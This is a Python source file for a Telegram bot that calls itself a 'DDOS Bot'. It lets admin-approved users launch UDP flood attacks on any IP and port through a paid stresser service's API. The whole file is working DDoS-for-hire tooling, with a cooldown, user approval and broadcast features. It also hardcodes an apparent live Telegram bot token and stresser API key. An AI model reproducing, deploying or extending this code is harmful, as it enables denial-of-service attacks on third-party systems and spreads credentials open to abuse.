import telebot
import subprocess
import datetime
import os
import logging
import time
import requests
import json
from pytz import timezone

# Configure logging for easier debugging
logging.basicConfig(filename='bot.log', level=logging.DEBUG,
                    format='%(asctime)s - %(levelname)s - %(message)s')
                    
# Insert your Telegram bot token here
bot = telebot.TeleBot('6921680287:AAFeMPMcgN-H6-ITV-qGrN4c12UQZMMfsHg')

# Owner and admin user IDs
owner_id = "6281757332"
admin_ids = ["0", "6281757332"]

# File to store allowed user IDs
USER_FILE = "users.txt"

# Dictionary to store last attack time
user_last_attack = {}
allowed_user_ids = []

# API Configuration
API_KEY = "sk_live_2003892d0f07f1bf1dae6fcef33678b73d0fdac68dcf0f3e71f1873de9b2a705"
API_BASE_URL = "https://satellitestress.st/api/v1/attack/start"

# Read allowed user IDs from a file
def read_users():
    try:
        with open(USER_FILE, "r") as file:
            return [line.split()[0] for line in file.readlines()]
    except FileNotFoundError:
        return []

allowed_user_ids = read_users()

# Generate a formatted attack response
def start_attack_reply(message, target, port, duration):
    user_info = message.from_user
    username = user_info.username if user_info.username else user_info.first_name
    response = (
        f"🚀 **Attack Initiated!** 🚀\n\n"
        f"🔴 **Target IP:** {target}\n"
        f"🌵 **Target Port:** {port}\n"
        f"⏳ **Duration:** {duration} seconds\n\n"
        f"🔥 **Attack in Progress...** 🔥"
    )
    bot.reply_to(message, response)

# Check cooldown
def check_cooldown(user_id):
    current_time = time.time()
    last_attack_time = user_last_attack.get(user_id, 0)
    wait_time = 240 - (current_time - last_attack_time)
    return wait_time

# Convert to IST
def convert_to_ist(timestamp):
    ist = timezone('Asia/Kolkata')
    return timestamp.astimezone(ist)

# SatelliteStress API Attack function
def api_attack(target, port, time_duration):
    api_url = f"{API_BASE_URL}?key={API_KEY}&host={target}&port={port}&time={time_duration}&method=UDP-BIG"
    
    try:
        response = requests.get(api_url, timeout=10)
        response.raise_for_status()
        return response.json()
    except:
        return None

# Handler for /start command
@bot.message_handler(commands=['start'])
def start(message):
    welcome_message = (
        "🎉 **Welcome to the DDOS Bot!** 🎉\n\n"
        "You're about to unlock powerful features, but before you can start, you'll need approval from an admin.\n\n"
        "To get started, simply reach out to an admin or the owner to gain access to the bot's full potential.\n\n"
        "🚀 **Excited to get started?** Contact an admin for approval and you'll be ready to go!\n"
        "👉 **Remember, only approved users can access the /attack command!**"
    )
    bot.send_message(message.chat.id, welcome_message)
    
# Handle /attack command
@bot.message_handler(func=lambda message: message.text and (message.text.startswith('/attack') or not message.text.startswith('/')))
def handle_attack(message):
    user_id = str(message.chat.id)

    if user_id in allowed_user_ids or user_id == owner_id or user_id in admin_ids:
        wait_time = check_cooldown(user_id)

        if wait_time > 0:
            response = f"⏳ **Cooldown Active!**\nPlease wait {wait_time:.2f} seconds before initiating another attack."
        else:
            command = message.text.split()
            if len(command) == 4 or (not message.text.startswith('/') and len(command) == 3):
                if not message.text.startswith('/'):
                    command = ['/attack'] + command
                target, port, time_duration = command[1], int(command[2]), int(command[3])

                if time_duration > 240:
                    response = "❌ **Error:** Time interval must be less than 240 seconds."
                else:
                    user_last_attack[user_id] = time.time()
                    start_attack_reply(message, target, port, time_duration)
                    
                    # Call the API (silently)
                    api_attack(target, port, time_duration)
                    
                    # Simple success response without API details
                    response = f"✅ **Attack Completed Successfully!**\n\n🎯 Target: {target}:{port}\n⏱️ Duration: {time_duration} seconds"
            else:
                response = "⚠️ **Please provide the attack in the format:** `<HOST> <PORT> <TIME>`\n\nExample: `/attack 192.168.1.1 80 180`"
    else:
        response = (
            "⛔ **Unauthorized Access!** ⛔\n\n"
            "Oops! It seems like you don't have permission to use the /attack command. To gain access, you can:\n\n"
            "👉 **Contact an Admin or the Owner for approval.**\n"
            "🚀 Ready to supercharge your experience? Take action and get ready for powerful attacks!"
        )
    bot.reply_to(message, response)

# Handle /myinfo command
@bot.message_handler(commands=['myinfo'])
def my_info(message):
    user_id = str(message.chat.id)
    user_info = message.from_user
    username = user_info.username if user_info.username else user_info.first_name
    
    if user_id in allowed_user_ids or user_id == owner_id or user_id in admin_ids:
        response = (
            f"🔑 **Your Access Information**\n\n"
            f"👤 **Username:** @{username}\n"
            f"🆔 **User ID:** {user_id}\n"
            f"✅ **Access:** Granted\n"
        )
    else:
        response = (
            "🚫 **You don't have access to the bot!**\n\n"
            "Please contact an admin to gain access."
        )
    
    bot.send_message(message.chat.id, response)

# Handle /approveuser command
@bot.message_handler(commands=['approveuser'])
def approve_user(message):
    user_id = str(message.chat.id)
    if user_id == owner_id or user_id in admin_ids:
        command = message.text.split()
        
        if len(command) == 2:
            user_to_approve = command[1]
            if user_to_approve not in allowed_user_ids:
                allowed_user_ids.append(user_to_approve)
                with open(USER_FILE, "a") as file:
                    file.write(f"{user_to_approve}\n")
                bot.send_message(message.chat.id, f"✅ User {user_to_approve} has been approved.")
                logging.info(f"User {user_to_approve} approved by {user_id}.")
            else:
                bot.send_message(message.chat.id, "❌ This user is already approved.")
        else:
            bot.send_message(message.chat.id, "⚠️ **Usage:** /approveuser <user_id>")
    else:
        bot.send_message(message.chat.id, "❌ **You are not authorized to approve users.**")

# Handle /removeuser command
@bot.message_handler(commands=['removeuser'])
def remove_user(message):
    user_id = str(message.chat.id)
    if user_id == owner_id or user_id in admin_ids:
        command = message.text.split()
        
        if len(command) == 2:
            user_to_remove = command[1]
            if user_to_remove in allowed_user_ids:
                allowed_user_ids.remove(user_to_remove)
                with open(USER_FILE, "w") as file:
                    for user in allowed_user_ids:
                        file.write(f"{user}\n")
                bot.send_message(message.chat.id, f"❌ User {user_to_remove} has been removed.")
                logging.info(f"User {user_to_remove} removed by {user_id}.")
            else:
                bot.send_message(message.chat.id, "❌ This user is not in the allowed list.")
        else:
            bot.send_message(message.chat.id, "⚠️ **Usage:** /removeuser <user_id>")
    else:
        bot.send_message(message.chat.id, "❌ **You are not authorized to remove users.**")
        
# Handle /broadcast command
@bot.message_handler(commands=['broadcast'])
def broadcast(message):
    user_id = str(message.chat.id)
    if user_id == owner_id:
        command = message.text.split(maxsplit=1)
        
        if len(command) == 2:
            broadcast_message = command[1]
            success_count = 0
            for user in allowed_user_ids:
                try:
                    bot.send_message(user, broadcast_message)
                    success_count += 1
                    logging.info(f"Sent broadcast to user {user}")
                except Exception as e:
                    logging.error(f"Error sending broadcast to {user}: {e}")
            bot.send_message(message.chat.id, f"✅ Broadcast sent to {success_count}/{len(allowed_user_ids)} users.")
        else:
            bot.send_message(message.chat.id, "⚠️ **Usage:** /broadcast <message>")
    else:
        bot.send_message(message.chat.id, "❌ **You are not authorized to send broadcasts.**")

# Handle /allusers command
@bot.message_handler(commands=['allusers'])
def all_users(message):
    user_id = str(message.chat.id)
    if user_id == owner_id or user_id in admin_ids:
        response = "👥 **List of All Approved Users:**\n\n"
        if allowed_user_ids:
            for user in allowed_user_ids:
                response += f"🆔 `{user}`\n"
        else:
            response += "No approved users."
        bot.send_message(message.chat.id, response)
    else:
        bot.send_message(message.chat.id, "❌ **You are not authorized to view all users.**")

# Handle /adminhelp command
@bot.message_handler(commands=['adminhelp'])
def admin_help(message):
    user_id = str(message.chat.id)
    if user_id == owner_id or user_id in admin_ids:
        help_text = (
            "🤖 **Admin Commands:**\n\n"
            "🔹 `/approveuser <user_id>` - Approve a user to use the bot\n"
            "🔹 `/removeuser <user_id>` - Remove a user's access\n"
            "🔹 `/allusers` - View all approved users\n"
            "🔹 `/broadcast <message>` - Send a message to all approved users\n"
            "🔹 `/adminhelp` - Show this help message\n\n"
            "👑 **Owner Only:**\n"
            "🔹 `/broadcast` - Send broadcasts to all users"
        )
        bot.send_message(message.chat.id, help_text)
    else:
        bot.send_message(message.chat.id, "❌ You are not authorized to view admin commands.")

# Handle /help command
@bot.message_handler(commands=['help'])
def help_command(message):
    help_text = (
        "🤖 **Bot Commands:**\n\n"
        "🔹 `/attack <IP> <PORT> <TIME>` - Launch an attack (max 180 seconds)\n"
        "🔹 `/myinfo` - Check your access status\n"
        "🔹 `/start` - Welcome message\n"
        "🔹 `/help` - Show this help message\n\n"
        "📝 **Example:** `/attack 34.0.12.76 14644 60`\n\n"
        "⚠️ **Note:** You need admin approval to use this bot."
    )
    bot.send_message(message.chat.id, help_text)

# Main polling loop
def start_polling():
    while True:
        try:
            bot.polling(none_stop=True, interval=0)
        except Exception as e:
            logging.error(f"An error occurred in polling: {e}")
            time.sleep(5)

if __name__ == "__main__":
    print("Bot started successfully!")
    start_polling()